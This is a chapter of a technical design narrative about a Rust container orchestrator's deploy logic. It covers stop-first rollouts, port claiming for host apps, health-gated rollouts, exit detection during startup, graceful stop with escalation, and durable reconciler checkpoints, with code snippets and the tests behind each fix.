Two instances of one app on one node share one managed volume. That's the design (`volumes/<namespace>/<app>/<path>`, one directory per app), and it's why a restart finds its data. So for a few seconds two shells appended to the same file. The new one read `21925` as the last line, the old one appended `21926`, and then the new one appended its own `21926`. Every acknowledged number was still in the file. It just had one of them twice, and a database with two processes appending to its write-ahead log wouldn't get off so lightly.

The fix is a rule, not a knob. `DeployConfig::for_app` is what a node rolls an app out with: the app's own `[deploy]` table, except that an app with a managed volume always rolls stop-first (`max_surge = 0`, `max_unavailable` at least 1), and blue-green (which is one big surge) falls back to that too:

```rust
pub fn for_app(spec: &crate::config::app::AppSpec) -> Self {
    let mut cfg = spec
        .deploy
        .as_ref()
        .map(Self::from_spec)
        .unwrap_or_default();
    if spec.volumes.iter().any(|volume| volume.source.is_none()) {
        cfg.strategy = DeployStrategy::Rolling;
        cfg.max_surge = 0;
        cfg.max_unavailable = cfg.max_unavailable.max(1);
    }
    cfg
}
```

`spec.deploy.as_ref().map(Self::from_spec)` reads as: if there's a `[deploy]` table, parse it; `as_ref` borrows the `Option`'s contents rather than moving them out of `spec`, and `unwrap_or_default` supplies `DeployConfig::default()` when there's none. Host-path volumes (`source = "/srv/..."`) are left alone: the operator chose to share that directory and knows whether its users can.

Stop-first costs a moment of unavailability on every redeploy of a volume app. We could have kept surge-first and fenced the volume instead (a lock file, or a lease the new instance waits on), but that asks every workload to cooperate, and the busybox loop that caught this never would. Kubernetes has the same trap: a `Deployment` with a `ReadWriteOnce` claim will happily run old and new pods on one node, which is why databases go in a `StatefulSet`. We'd rather not make you know that.

The regression tests replay the grill's call log like the `max_surge` tests above: a volume app's redeploy must never have two instances live at once, a blue-green volume app must roll stop-first, and a host-path-only app keeps its surge. The soak's own check got fixed in the same change. Its `awk` stopped at the first line out of place and printed `LAST` from its `END` block, and `END` runs even after `exit`, so a file with one repeated line read as a file cut off at that line, below thousands of later ACKs. That looked like lost data for an hour. The check now reads the whole file and says which values are missing (lost data), which appear twice (two writers) and what the highest one is.

Stop-first makes that redeploy safe. It was also unnecessary: the adopted writer already ran exactly what the placement asked for. Chapter 14 ("Adopted, and already done") shows how the reconciler now asks the agent about its adopted instances and records such a placement as applied without deploying it at all.

### One port, one listener

A host app has the same problem with its port. An `exec` or `script` app runs on the node itself, with no network namespace of its own, so `port = 8080` means it listens on the node's 8080, and the health probe asks `127.0.0.1:8080`. With the default `max_surge = 1` a redeploy starts v2 while v1 still holds the port. v2 fails to bind and exits, the rollout can't record a replacement that's already gone, and Bun rolls back. Every redeploy of every one-replica host app with a port did that. It was also wrong when it didn't: a replacement that bound the port with `SO_REUSEPORT` would have had its health checked by whichever process the kernel picked, quite possibly the old one.

The agent gym found it, though not straight away. Its `health-restart` scenario deploys a healthy `web` v1, then a v2 that starts failing its health check, and expects Bun to restart v2. Both versions run `testapp` on one fixed port, so v2 never started at all. Small local models still scored "correct" on 9 November: the prompt says the app keeps restarting, and `health_check_failing` was a good guess. That record even says the cluster reported a failed rollout first. The 0.3.5 exit test, where stronger agents reported what they actually saw, is what caught it (#2599). We bisected expecting a regression and found none: the 9 November build behaves the same. A scenario's answer key needs its own check that the fault happened, not just a scorer.

The fix is one more condition in `DeployConfig::for_app`:

```rust
let managed_volume = spec.volumes.iter().any(|volume| volume.source.is_none());
let host_port = spec.port.is_some() && spec.runs_on_host();
if managed_volume || host_port {
    cfg.strategy = DeployStrategy::Rolling;
    cfg.max_surge = 0;
    cfg.max_unavailable = cfg.max_unavailable.max(1);
}
```

An image app is left alone: on runc each instance gets its own address and Bun allocates it a host port of its own, so v1 and v2 never compete for one. The `proc-rollout.toml` example had always asked for `max_surge = 0` by hand, with a comment explaining why. A rule everyone has to know is a rule Bun should apply. The tests are a unit test of `for_app` and an integration test that deploys `testapp` on a fixed port through a real `ProcessGrill`, redeploys it and checks that v2 now answers on that port.

### Where the service points

Fixing #2599 raised a question nobody had checked: when something *else* reaches a host app, through its service name or the ingress, which port does it land on? Bun gives every instance with a `port` a host port from the node's allocator (10000 to 32767 by default). For an image app that's the right answer, because runc maps the allocated port onto the container's `port`, and the backend Bun publishes is that mapping. A host app has no mapping. `ProcessGrill` never looks at `port_mapping`, the app isn't told the allocated number, and it listens on the `port` it was given. Bun published `127.0.0.1:<allocated>` all the same, so the ingress answered 502 and the eBPF connect hook sent a VIP's traffic to a port nobody listened on (#2601).

The ingress tests had been working around it for months. Their harness pinned the allocator's range to exactly the port a stand-in listener held, with a comment calling the allocated port "a fiction unless the process really listens there". A fixture that has to explain why the real path can't be used is a bug report nobody filed.

The two ways out were to tell the app its allocated port (a `PORT` variable, as Heroku does) or to publish the port the app already listens on. The first changes what every host app has to do, and a host binary the operator didn't write won't read our variable. So a host app's instance now claims its own `port`:

```rust
pub(crate) async fn claim_host_port(
    &self,
    spec: &AppSpec,
    app: &crate::meat::AppId,
) -> Result<Option<u16>, crate::grill::port::PortError> {
    let Some(port) = spec.port else {
        return Ok(None);
    };
    if spec.runs_on_host() {
        self.port_allocator.share(port, app).await?;
        return Ok(Some(port));
    }
    self.port_allocator.allocate().await.map(Some)
}
```

`let ... else` is Rust's guard clause: bind the pattern or run the `else` block, which has to leave the function. The local backend and the report the leader builds the cluster catalogue from read the instance's `host_port` as it is, so they now agree with where the app listens without knowing what kind of app it is. Only the code that holds a port again after a restart has to know: adoption and startup retirement check the launch's `host_process` flag, because a host app's port is shared and a container's is its own. Both a fresh deploy and a rolling replacement go through `claim_host_port`, so they can't disagree.

Why `share` and not `reserve`? The first version reserved the port outright, so a second claim failed with `port 8080 is already reserved`. That felt honest: two processes can't both listen on 8080. The cluster suite disagreed. Placement didn't yet know a host app's port is a per-node resource, so it happily put two replicas of one host app on a node. Refusing the second turned a replica that fails to bind (and says so) into an orchestrator retrying a deploy forever. The node isn't the place to fix a placement rule; the scheduler learned it in the same release (#2611, Chapter 2's "A port is a per-node resource"). Meanwhile the allocator learned a second kind of hold: a shared port remembers which app holds it and counts that app's claims, stays out of `allocate`'s hands while any remain, and goes back to the pool when the last instance holding it retires.

Sharing has limits, and a review of the first version found where. Two *different* host apps on one port are worse than two replicas of one: each one's service routes to whichever process won the bind, and its health check is answered by the other app. So `share` takes the owning `AppId`, and another app's claim is refused by name, `host app default/web already listens on port 8080 on this node`. A port Bun serves on itself (80, 443, 53, the registry's, the API's) is refused too, or a host app's service would take over the destinations of Bun's own listeners. And a port an image app was allocated can't be shared, because its DNAT rule would shadow the host app; that refusal now says "published for a container" instead of a bare "already reserved". The `excluded` set was already there for `allocate`; `share` had simply forgotten to look at it.

A second review asked about the callers that *aren't* in the host's network namespace. A host app's local backend is `127.0.0.1:8080`, and that's right for the ingress and for other host apps. A container has a network namespace of its own. When it dials the host app's VIP, the connect hook prefers the healthy local backend and rewrites the connection to `127.0.0.1:8080`, which is the *container's* loopback. If the container happens to listen on 8080 itself, it quietly talks to itself; otherwise it gets `ECONNREFUSED`. The tests hadn't caught it, because they all dialled from the test process, in the host's namespace. A new eBPF test dials from a cgroup in a network namespace of its own, the way a container does, and fails.

This isn't new with #2601: the allocated port was unreachable from a container too. We tried publishing a host app at an address of the node's own instead: its advertised address, or the containers' bridge gateway on a node that advertises loopback. A third review took that apart. The gateway only exists while some container's veth holds it, so on a node with no container running, the ingress timed out where `127.0.0.1` used to work. The node firewall's input chain drops traffic that arrives from a veth for ports inside the allocator's range. A backend already journalled before a restart kept its old address. And rootless runc's slirp network reaches the host differently again. No one published address serves a caller in the host's namespace and a caller in a container's. The fix that would is per-caller: the connect hook knows the caller's cgroup, so it could rewrite a host app's backend to `127.0.0.1` for host processes and to an address the caller can route to for containers.

So the gap is known and open: #2617. Until it's fixed, a container that needs a host app on its own node can't use the service name. The ignored eBPF test is waiting for the fix.

The isolation map is the other half of this. `destination_entries` writes a `DestinationKey` for every backend address, so the connect hook can refuse a caller from another namespace that dials a service's real address instead of its VIP. A key on `127.0.0.1:8080` owned by a host app in namespace `a` would make a container in namespace `b` get `EPERM` from its *own* `localhost:8080`, since the hook knows a caller only by its cgroup, not its network namespace. With a random allocated port that was rare; with everyone's favourite port it's common. So `destination_entries` claims nothing on `127.0.0.1`, for a host app's local backend or for the catalogue of a node that advertises loopback.

That map protects less than it might look. For a host app, only the node address and port the catalogue names, `node_ip:8080`, is keyed. A container in another namespace can still reach the host app at the bridge gateway, and another host app can reach it at `127.0.0.1`, `0.0.0.0` or `::1`, because a host app listens on the node itself, and only one of its addresses is in the map. That was just as true before this change: a host app's real port was never keyed at all. Namespace isolation is a property of containers. A host app shares the node's network with everything on it, and the VIP's own check is the only one that holds for it.

Restarts needed the same care. When Bun restarts, it adopts its surviving instances and holds their ports again, and a host app now holds its declared port, which may since have become someone else's: another host app that came up meanwhile, or one of Bun's own ports after an operator turned the ingress on at 80. The first version answered with an error from adoption, and Bun's startup failed on it, then failed again under systemd, in a loop. Now that instance is stopped and retired with an event that says which port and why, and Bun starts without it. Records load in instance-id order, so which of two clashing survivors keeps the port is the same on every start. An instance waiting for its startup retirement takes no claim in the allocator if it's a host app: it's on its way out, and its port was never the allocator's to hand out. Only the perimeter keeps that port closed to outsiders until the old process has gone (Chapter 3, "A set that follows the allocator"). That also retired a parser. The first version named the retiring instance's app by reading its id, and `default__api-g2-0` reads as generation 2 of `api` as easily as replica 0 of `api-g2`. A name that can't be parsed back reliably isn't an owner.

The regression tests run `testapp` as a `script` app on a port outside the allocator's range. One asks for it by host name through a real ingress listener, one resolves the service and connects to the backend it names, and one, in the Linux eBPF suite, connects to the service's VIP from the host's network namespace and lets the kernel's connect hook pick the backend. All three failed before the change: the ingress with 879 consecutive 502s, the VIP with `Connection refused` for 20 seconds. The ingress harness lost its workaround in the same change.

The service test failed once more, in December, on a laptop busy with other builds: nothing answered at the resolved backend for 20 seconds (#3030). Those 20 seconds had to cover two things, `testapp` starting from cold on a loaded host and the reply itself. And the port came from `bind(0)`: bind a listener on port 0, read the port the kernel chose, drop the listener, hand the number to the app. That port is free only until it's dropped. Worse, on macOS a wildcard bind, `0.0.0.0:P` with `SO_REUSEADDR` as tokio sets it, succeeds even while another process listens on `127.0.0.1:P`, and the kernel then sends every loopback connection to the more specific listener. So `testapp` starts happily, and the test talks to someone else's server. Now both host-app tests lease their port from the fixtures' range, 27000 to 30000, which lies below every ephemeral range, so the kernel never hands it out. The service test's app declares an HTTP health check probed every second, and the test waits, behind a 45-second hang guard (nextest kills a test at 60), for the instance to be ready: something answered HTTP on that port. Only then does a ten-second bound start, for requests to an app that's known to be listening. If that ever fails, its message carries the node's status, so we'll see whether the app was restarting or running.

An audit after the fix found the same pattern in more than twenty other places: Rust tests, a Python soak test, the appliance's boot check and a release smoke script, each taking a port from `bind(0)`, dropping it, and handing the number to something that bound it later. Some handed it to a child process, some bound it again themselves, and some relied on a dropped port staying dead so a connection to it would be refused. The rule now is short: never hand a released port to another process; lease it. The leasing helper moved from the integration tests' support code into `src/testkit/ports.rs`, so the crate's own unit tests can lease too, and the Python scripts take the same file lock, in the same range, through `leased_ports.py`. A port that must refuse connections is port 1, as `refused_address()` has been since #1844.

The audit missed two. A sidecar test (#3394) wanted a health check that never passed, and pointed it at a port it had taken from `bind(0)` and dropped. In a coverage run, with eight tests at a time on a slow runner, the check passed: something else had been given that port and answered. Forcing the race, by binding the freed port in the helper itself, fails the test with the same message every time. The fix is port 1 again. The second was a test that drops a listener on purpose, so a probe that passed starts failing, and that needs a port that refuses only after a while. Port 1 can't do that, so that test now binds a leased port, which no other test can be handed once the listener goes.

### "Healthy" has to mean the app answered

One more audit finding, and it's the one that would have hurt most in production. The opening of this chapter promised "health-check each new instance before moving on". The live path's version of that promise was a poll on `grill.state == Running` — the *runtime's* view. The process came up, the container didn't crash, so: healthy, publish the backend, retire an old instance. At no point did anyone ask the app the question the operator configured: does `GET /healthz` return 200?

Run the failure through. You ship a version with a broken database password. The process starts fine — it only discovers the bad credential when the health check's handler tries to connect. The old rolling path sees `Running`, announces "healthy ✓", routes traffic to it, and drains the instance that was actually serving. Repeat per replica, and a config typo has replaced your whole healthy fleet with instances that answer every request with a 500. The health check you configured does eventually run — after the deploy finalises, when the ordinary monitoring tick picks the instance up and marks it `Unhealthy` three probes later. The system notices; it just notices after the damage rather than instead of it.

The reason the check couldn't run earlier is structural, and worth understanding. During a rollout, the replacement instance doesn't exist in the supervisor yet — it's the deploy worker's private business until the finaliser installs it. The steady-state health tick probes instances the supervisor knows about, so mid-deploy there is nothing for it to probe. Registering the instance earlier would have meant the restart driver and the deploy worker fighting over a half-created instance (we already met that hazard with retirement). The fix goes the other way: the deploy worker, which already owns every wait, gates itself. `wait_instance_healthy` waits for `Running`, then — when the app declares a health check — runs the same HTTP probe the monitoring tick uses (same config, same `initial_delay`, same thresholds) until it passes or the deploy's `health_timeout` expires. Only then is the backend published; on failure the existing rollback machinery takes over, and the old instances never stop serving. Apps without a health check keep the `Running`-only behaviour — we can't ask a question the operator didn't configure.

The tests for this had a blind spot worth confessing. Every deploy test drove a `MockGrill` whose `state()` says `Running`, so "container runs" and "app answers" were indistinguishable by construction — the gate could not be tested against a fake that has no notion of HTTP. The regression tests bind a real TCP listener on a loopback port, point the app's health check at it, and run the genuine probe (`probe_health` then, `probe` now) through the deploy: a responder that answers 500 must leave the old instance serving and the deploy rolled back; flip it to 200 and the rollout completes. When a bug survives because the test double can't express it, the fix needs a test the double isn't in.

In 0.4.0 the gate learnt the new probe kinds for free (#634). `wait_instance_healthy` calls the same `probe(config, host)` dispatcher the steady-state checks call, so a TCP-checked Redis is judged by a TCP connect during its rollout, at the gate's 500 ms cadence, exactly as it will be once it's serving. What "healthy" means here is now what chapter 1 calls *ready*. An exec probe keeps its own interval rather than the 500 ms cadence, since a process every half-second per replacement is a cost the node pays in its busiest minute.

The bound moved too. `health_timeout` defaulted to 60 seconds, so a database whose `startup_timeout` said ten minutes failed every deploy at one minute unless its author found a second knob. `DeployConfig::health_wait` now answers "how long does a replacement get?" from the app. The rolling path, blue-green, the rollback and the leader's terminal timeout for the whole deploy all call it, so they can't disagree.

The first version answered `health_timeout`, else the check's `startup_timeout`, written or not. Review found what that cost. With no `[deploy]` table, every app with a check waited the default 300 s window per replica, so a broken image held each replica for five minutes before it rolled back, and `relish apply --wait`, whose own default is also 300 s, said "not ready in time" at the very moment the rollback began. A blue-green set waited that long for every green replica; the leader's terminal timeout grew to hours. The 300 s default is how long a *running* instance gets to start before the node gives up on it. It isn't a deploy's patience.

So the wait now takes `startup_timeout` only when the app wrote one, which says "this thing really is slow". Without it the deploy keeps a bounded wait: the old minute, or the time the check needs to pass once (`initial_delay`, `threshold_healthy` intervals and one `timeout`) if that's longer. Two guards sit around it. Validation refuses a `health_timeout` too short for the deploy's gate to see `threshold_healthy` passes from `initial_delay` (it probes every half second, or every interval for exec), because every deploy would roll back before its check could pass. And `apply --wait` without `--timeout` now takes `DeployConfig::rollout_bound`, each replica's wait and drain one at a time (all at once for blue-green), plus a minute, so the waiting command always outlives the rollout it's waiting for.

### Saying what's wrong before giving up

Ship a version with a wrong health path and the gate works: the old version serves, and a minute later the deploy rolls back. During that minute `relish apply --wait` said this, sixty times:

```text
[   4s] web: 1/1 running; 1 starting on node-1; finishing the rollout
```

The node had known the answer since the first probe, half a second in. It just hadn't told anyone (#3375). The instance's status carries an `InstanceHealth`, built from the counters the steady-state checks keep, and those checks don't run on a replacement: the deploy worker probes it privately, so the counters are empty and the status says "starting" and nothing else. The gate we built above is the reason the caller couldn't see.

So the gate now tells the agent loop what it sees. `wait_instance_healthy` keeps a small `RolloutCheck` (when the wait began, its limit, the failed probes in a row and why the last one failed) and sends a copy after each probe, as one more `DeployOp`. It sends with `try_send`, which gives up at once if the channel is full. Every other `DeployOp` waits for its turn, but a deploy's `health_timeout` mustn't stretch because the loop is busy, and a dropped note costs nothing: the next probe sends another. The loop stores it on the instance and the status shows it as an `InstanceHealth` in the `starting` phase:

```rust
health: match (&instance.rollout_check, &instance.health_config) {
    (Some(check), _) if instance.state == ContainerState::Starting => {
        Some(check.health(now))
    }
    (_, Some(config)) => crate::bun::health::instance_health(
        instance.state,
        &instance.health_counters,
        config,
        now,
    ),
    (_, None) => None,
},
```

This `match` takes a pair, a *tuple*, so one arm can look at both values at once, and `_` stands for "whatever's there". The `if` after the first pattern is a *match guard*: the arm applies only when the pattern fits and the condition holds. A check left on an instance that's no longer starting can't show up, whatever order the messages arrive in.

An HTTP check used to say only that it was "answered with an error". `failure_words` now gives the status, `404`. That's a number the node read. The reason phrase beside it (`Not Found`) is text the app chose, and it stays out, for the reason chapter 1 gives: our words go in the status, the app's only where they're labelled. The same minute now reads:

```text
[   4s] web: 1/1 running; 1 starting on node-1, failing http port 8080 path /healthz: 404 (0s of 1m)
```

[Chapter 19](19-built-for-agents.md) shows what the command does with it.

Why wait the minute at all, then? Because a slow starter's first probes look exactly the same. A JVM that needs forty seconds to open its port fails eighty probes and is fine. We could have guessed (a 404 is surely final, a refused connection isn't), but plenty of apps answer 404 or 503 while they load their routes, and guessing wrong rolls back a good version. The person who wrote the app knows. `[deploy] max_failed_probes = 10` says "this starts fast, ten in a row is enough", and it's off unless somebody writes it. The gate compares it with the count it keeps already, so the feature is a few lines:

```rust
pub fn gives_up(&self) -> bool {
    self.max_failed_probes
        .is_some_and(|most| self.failed_probes >= most)
}
```

`is_some_and` is `Option`'s "there's a value, and it passes this test". With no limit set the answer is `false`, and there's no sentinel such as `0` for "unlimited" to forget about. Validation refuses a written `0`, because "give up after no failures" can't be what anyone meant.

It covers a rollout's new instances only. A first deploy has nothing to roll back to, so its instances keep their `startup_timeout`. A rollback's own restores never give up early either: `HealthGate::restore` drops the limit, since the previous version is the one that worked, and giving up on it would leave the app short.

`a_replacement_failing_its_check_says_so_in_its_status` drives both strategies with a responder that answers 404 and reads the status while the deploy is still going. `max_failed_probes_rolls_a_deploy_back_early_and_only_when_set` times the rollback with the limit and without it, and `a_slow_starter_inside_max_failed_probes_deploys` answers 503 three times, then 200, under a limit of four.

### An exited process isn't a slow starter

The gate had a bigger blind spot, and it took the agent gym to find it (#3444). Its crash-loop scenario deploys a `web` that prints `fatal: DATABASE_URL is not set` and exits after five seconds. Thirty-four seconds after that exit the instance read `starting`, with no pid, exit code 1 and no restarts, and `relish wtf` had nothing to say. What was everybody waiting for?

The gate was waiting for a port. It asked the runtime whether the process runs once, before its first probe, and never again. After that a refused connection was a refused connection, whether the app was still loading or long dead. With a declared `[health]` that had been true since 0.1.0, but the wait was a minute, and it ended with "failed its health check", which sounds plausible. Then 0.4.0 gave every app with a `port` an implicit TCP check and five minutes to pass it (chapter 1), and a crash on startup turned into a five-minute outage.

Couldn't the node's own supervision restart it? It watches every instance from `HealthWait` on, which is why a *first* deploy never had this bug. But a replacement stays `Starting` until the rollout is finalised, on purpose, so that a rollback can tear it down without a restart racing it. So the gate is the only thing looking, and it has to look at both:

```rust
tokio::select! {
    biased;
    exit = watch_for_exit(grill, id) => exited(exit),
    outcome = probe_until_healthy(grill, id, spec, container_ip, gate, notes) => {
        let Err(why) = outcome else {
            return Ok(());
        };
        process_exit(grill, id).await.map_or(Err(why), exited)
    }
}
```

We met `select!` and `biased` in chapter 1: the first future to finish wins, and the other is dropped, which cancels it. With `biased` an exit wins over a probe that something else on the port happened to answer. The last line, which the real code bounds with a two-second `timeout` so that a hung runtime can't outlast the deploy's own limit, covers a race: an `exec` probe of a process that has just gone fails before the watch looks again, and we'd rather report the cause than the symptom. `map_or` takes the value for `None` first, then the function for `Some`.

We had a choice here. Kubernetes restarts the new container with backoff and lets the rollout sit there until `progressDeadlineSeconds`, ten minutes by default. That forgives an app which exits once because its database wasn't up. It also means a bad deploy takes ten minutes to admit it. Ours already promised to stop a failed replacement at once and go back to what worked, and since nothing restarted a replacement before, no deploy that used to succeed fails now. It only fails sooner.

A first deploy keeps its restarts, because there's nothing to go back to. What it lacked was the reason. The state sweep knew that the process had gone, and threw the exit code away. Now `Observed::Exited` carries a `ProcessExit`, the instance keeps it while it starts again, and the status and the `restart` event say `exited with code 1`. It would have been easier to leave the code in the status's `exit_code` field. We nearly did. But a cold move reads that field as proof that the process is gone before another node may write to its volume, and a stale one would have said so about a process that was running again. Before you make a field mean a little more, look at who reads it.

`exit_while_starting.rs` in the agent's tests runs every kind of check against real processes, exiting early and late, with 0 and with 7, one replica and two. Before the fix all 28 rollouts took the full `health_timeout`; now they take under three seconds. `a_slow_starter_that_is_alive_still_deploys` opens its port two seconds late and must still pass.

#### And after the gate?

Fixing that left a question: who watches a replacement *between* its gate and the end of the rollout? Nobody did (#3451). With two replicas, the first could pass, exit a second later and stay down while the rollout retired the second old instance, called itself complete and only then noticed.

So every replacement that has passed is watched until the rollout is over. A later gate has to wait for its own instance *and* for an exit of any earlier one, and we don't know how many there are until we run. `select!` takes a fixed list of branches. For a list built at run time there's `FuturesUnordered`, a collection of futures that yields each one's result as it finishes:

```rust
let mut exits: FuturesUnordered<_> = passed
    .iter()
    .map(|id| async move { (id, watch_for_exit(grill, id).await) })
    .collect();
```

One trap: an empty `FuturesUnordered` yields `None` at once, which would read as "something exited" before any replacement had passed. With nothing to watch, `watch_passed` waits on `std::future::pending()`, a future that never finishes.

Waiting isn't enough, because between two waits the loop also *acts*. It looks again just before it takes each old instance out of routing, so in a rolling deploy one exit costs at most the retirement already under way. We let that one finish. Putting a draining instance back into routing would need every node that has dropped it to take it up again, for an instance that may already have its stop signal. Starting the old version afresh is slower, but we already had it and its tests.

Blue-green pays most for that choice. Blue drains all at once, so if green dies just after the switch, nothing serves until blue has drained, stopped and started again. `blue_green_serves_nothing_until_blue_has_drained_and_started_again` measures it. If you can't afford that gap, use rolling.

### Stop must wait for the process to actually exit

The second problem is subtler and it bit the ordinary `relish stop` too. The agent sent SIGTERM, then immediately marked the instance `Stopped` and moved on. But SIGTERM is a *request*. A process can take a moment to flush and exit, or ignore the signal entirely. Recording `Stopped` before the process is gone lets two sources of truth drift apart: the supervisor says "stopped", the container says "still running, still serving". That divergence is exactly the kind of lie that makes an orchestrator untrustworthy.

The fix is to wait for the exit and escalate if it doesn't come:

```rust
async fn stop_and_wait_for_exit(&self, id: &InstanceId, grace: Duration) {
    let _ = self.supervisor.grill().stop(id).await;   // SIGTERM
    let deadline = Instant::now() + grace;
    while Instant::now() < deadline {
        if matches!(self.supervisor.grill().state(id).await, Ok(ContainerState::Stopped)) {
            return;                                     // clean exit
        }
        tokio::time::sleep(Duration::from_millis(100)).await;
    }
    if !matches!(self.supervisor.grill().state(id).await, Ok(ContainerState::Stopped)) {
        let _ = self.supervisor.grill().kill(id).await; // SIGKILL
    }
}
```

SIGTERM, poll for the exit up to a grace period, then SIGKILL whatever's left. The `shutdown_all` path had this pattern already; now the ordinary stop and the rolling retire share it. Only once the runtime confirms the exit does the supervisor record `Stopped`. Container state and supervisor state can't diverge, because we don't write the second one down until the first one is true.

Well, almost. Look at the last line of that listing: `let _ =` throws away the result of `kill`, and nothing checks that SIGKILL actually worked. We come back to that hole in "A deploy owns what it starts" below.

The tests pin all three behaviours honestly. One holds an in-flight request open through the live proxy and asserts the drain doesn't complete until the request returns. One drives a rolling redeploy and asserts the new instance's `start` lands before the old instance's `stop` — surge-first, availability preserved. And one makes the mock runtime ignore SIGTERM, then asserts the stop escalates to `kill` rather than lying that the app is down.

## What we learned

### An abstraction has to fit its runtime

The CLAUDE.md says "Don't write a trait until you have two implementations." The `DeployDriver` trait followed the letter of that rule (a mock and a production driver) and broke its spirit: the production driver was always "eventually", and when the agent turned out to be async it never arrived. A trait with one live implementation is a model, and a model that the production code doesn't run drifts. We'd rather have one deploy path with a pure planner in the middle than two that might disagree.

### Drain errors are non-fatal for a reason

The first version treated drain failures as deploy errors. A deploy would fail because one in-flight request didn't finish before the 10-second drain timeout. The operator would see "deploy failed", panic, check the logs, find nothing wrong, and re-deploy. Same thing would happen again if a slow request was in flight.

Making drain non-fatal was a one-character change (`?` to `let _ =`). It fixed the false-failure problem completely. Sometimes the right abstraction is less error handling, not more.

### Rollback uses the same planner, backwards

We considered a separate rollback procedure. Then we realised rollback is a rollout in reverse: the previous spec is the "new" version, the healthy replacements are the "old" instances, and `plan_rolling_step` decides the order within the same surge and unavailable budget. One planner, two directions, no second set of rules to keep in step.

## Tests

We wrote the tests before the code, as the roadmap demands, and they fall into three layers.

### Planner and transition tests: the rules in isolation

`plan_rolling_step` and the phase transitions are pure: feed them numbers or an event, check the answer. No I/O, no async, no mocks. So `src/meat/deploy_types.rs` holds one small test per rule, named as sentences:

```rust
#[test]
fn step_failed_with_auto_rollback_goes_to_reverting() { ... }

#[test]
fn surge_exhausted_by_pending_instances_waits() { ... }
```

Every valid transition gets a test, and so do the forks that depend on config (`auto_rollback` on versus off). Because the `match` is exhaustive, we don't need a test for "what happens on an undefined transition" beyond one check that it returns `DeployError::InvalidTransition`. The planner tests walk whole rollouts (`default_surge_keeps_one_spare_and_never_dips`, `zero_surge_replaces_in_place`, `extra_old_instances_are_retired`) and the one combination validation must refuse (`both_bounds_zero_is_stuck_and_rejected_by_validation`). In `src/bun/agent/deploy_ops.rs`, `deploy_history_keeps_the_newest_fifty_entries_per_app` records 120 deploys of one app and checks the window holds the newest fifty without pushing out another app's entries.

### Agent tests: the real worker, a fake runtime

`src/bun/agent/tests/` drives the real deploy worker against `MockGrill`: `rolling_redeploy_completes_when_the_probe_passes`, `rolling_redeploy_rolls_back_when_the_probe_fails`, `rolling_redeploy_halts_without_reverting_when_auto_rollback_is_false`, `rolling_redeploy_honours_max_surge` and `rolling_redeploy_honours_zero_surge`. These run in milliseconds too, because no container is ever started, and they test the code that ships, not a model of it.

### Integration tests: the real agent

`tests/integration.rs` exercises the agent end to end with a real (process-backed) runtime: `deploy_app_reaches_running`, `health_check_failing_app_never_reaches_running`, `job_runs_to_completion`, `job_failed_retries_then_fails`, `init_container_success_allows_app_start`, and `init_container_failure_prevents_start`. These are slower (they spin up the agent and poll real state) but they prove the wiring the fake runtime can't.

### Running them

Everything in this chapter runs under a plain:

```sh
cargo test
```

There are no gated tests here: no eBPF, no root, no network, no platform-specific runtime. (Those arrive in the networking, registry, and chaos chapters.) To run just this chapter's suites:

```sh
cargo test --lib meat::deploy_types     # planner and transition tests
cargo test --lib bun::agent::tests      # the deploy worker against MockGrill
cargo test --test integration           # full agent lifecycle
```

A failing planner or transition test names the exact rule that broke (`step_failed_without_auto_rollback_goes_to_halted`), which tells you which `match` arm regressed without reading a stack trace.

## Applied means done, not queued

The per-node reconciler (Chapter 2) is what actually converges a node onto the leader's plan: it polls `GET /v1/placements/{node}`, and for any app whose assignment appeared or changed, it hands the agent a `Deploy` command. To avoid re-deploying the same thing every two seconds, it remembers what it last applied in a small map: `(name, namespace) → fingerprint`, where the fingerprint is the serialised spec. Same fingerprint next tick? Skip it.

Two things were wrong with that map, and they're the kind of wrong that only bites in production.

First, "applied" meant "I put the command on the queue", not "the deploy succeeded". The reconciler marked the fingerprint applied the instant the channel `send` returned `Ok` — before a single container started, before any health check passed. A deploy that failed *after* acceptance (bad image, port clash, a crash on start) was recorded as done and never retried. The node sat there convinced it had converged onto an app that wasn't running.

The fix is to wait for the deploy's *terminal* outcome. The agent already streams `ApplyEvent`s back over a channel — `Progress`, then a final `Complete` or `Error`. So instead of draining and discarding those events, the reconciler now reads them to the end and only records the fingerprint on `Complete`:

```rust
async fn deploy_succeeded(mut events: mpsc::Receiver<ApplyEvent>) -> bool {
    while let Some(event) = events.recv().await {
        match event {
            ApplyEvent::Complete { .. } => return true,
            ApplyEvent::Error { .. } => return false,
            _ => {}
        }
    }
    false
}
```

If the deploy fails, `applied` is left untouched, so the next tick retries it. "Applied" now means what it says.

That `bool` had a cost we only noticed while chasing a flaky test. A Runc init container kept failing its first deploy, and all a node's log said was that it had retried. The agent's `Error` event said which init container failed, but the `ApplyEvent::Error { .. }` pattern threw the message away (`..` means "ignore the remaining fields"). Even the agent's message was thin: "init container 0 failed". The real reason, `runc run failed: container's cgroup is not empty`, sat in a file on disk that nobody read.

So the function became `deploy_outcome`, and it returns a `Result` whose error says why:

```rust
enum DeployWaitError {
    Failed(String),      // the agent's own message
    Closed,              // the stream ended without an outcome
    TimedOut(Duration),  // no terminal event in time
}
```

The reconciler logs that error before it retries. At the other end, when an init container fails the agent reads the last 400 bytes of what the runtime wrote to its stderr and appends them to the failure, next to the exit code. It reads a tail with a seek rather than the whole file, because an init container that dumps megabytes of output and then fails shouldn't get megabytes into a log line. Now the node's log says `init container 0 failed for instance default__web-0: exited with code 1: runc run failed: container's cgroup is not empty: 1 process(es) found`, and you know where to look.

Second, the map lived only in memory. Restart bun — a crash, a self-upgrade — and it forgot everything it had applied. On the next tick it would re-deploy *every* assigned app from scratch, even ones already happily running, churning containers for no reason. So the applied map is now durable: a tiny JSON checkpoint written atomically (temp file, then rename, so a crash mid-write can't leave a torn file) and reloaded on boot. A restarted reconciler picks up where it left off. A missing checkpoint loads empty. A corrupt or unreadable one refuses to reconcile, because treating it as empty would forget apps this node still runs. The checkpoint is self-describing JSON with a `schema` field, so a future format change fails loudly instead of mis-parsing an old file into nonsense.

Put the two fixes together and the restart story is nearly correct. The remaining gap: a worker receives `api`, starts a container and dies before recording success. While it's down, you remove `api`. On restart the checkpoint has no entry for it, so nothing ever retires that container. It has fallen between two records. So each entry is now one of two states:

```rust
pub enum AssignmentState {
    /// Ownership is durable, but deployment has not been confirmed.
    Pending,
    /// The assignment completed successfully at this serialised specification.
    Applied { fingerprint: String },
}
```

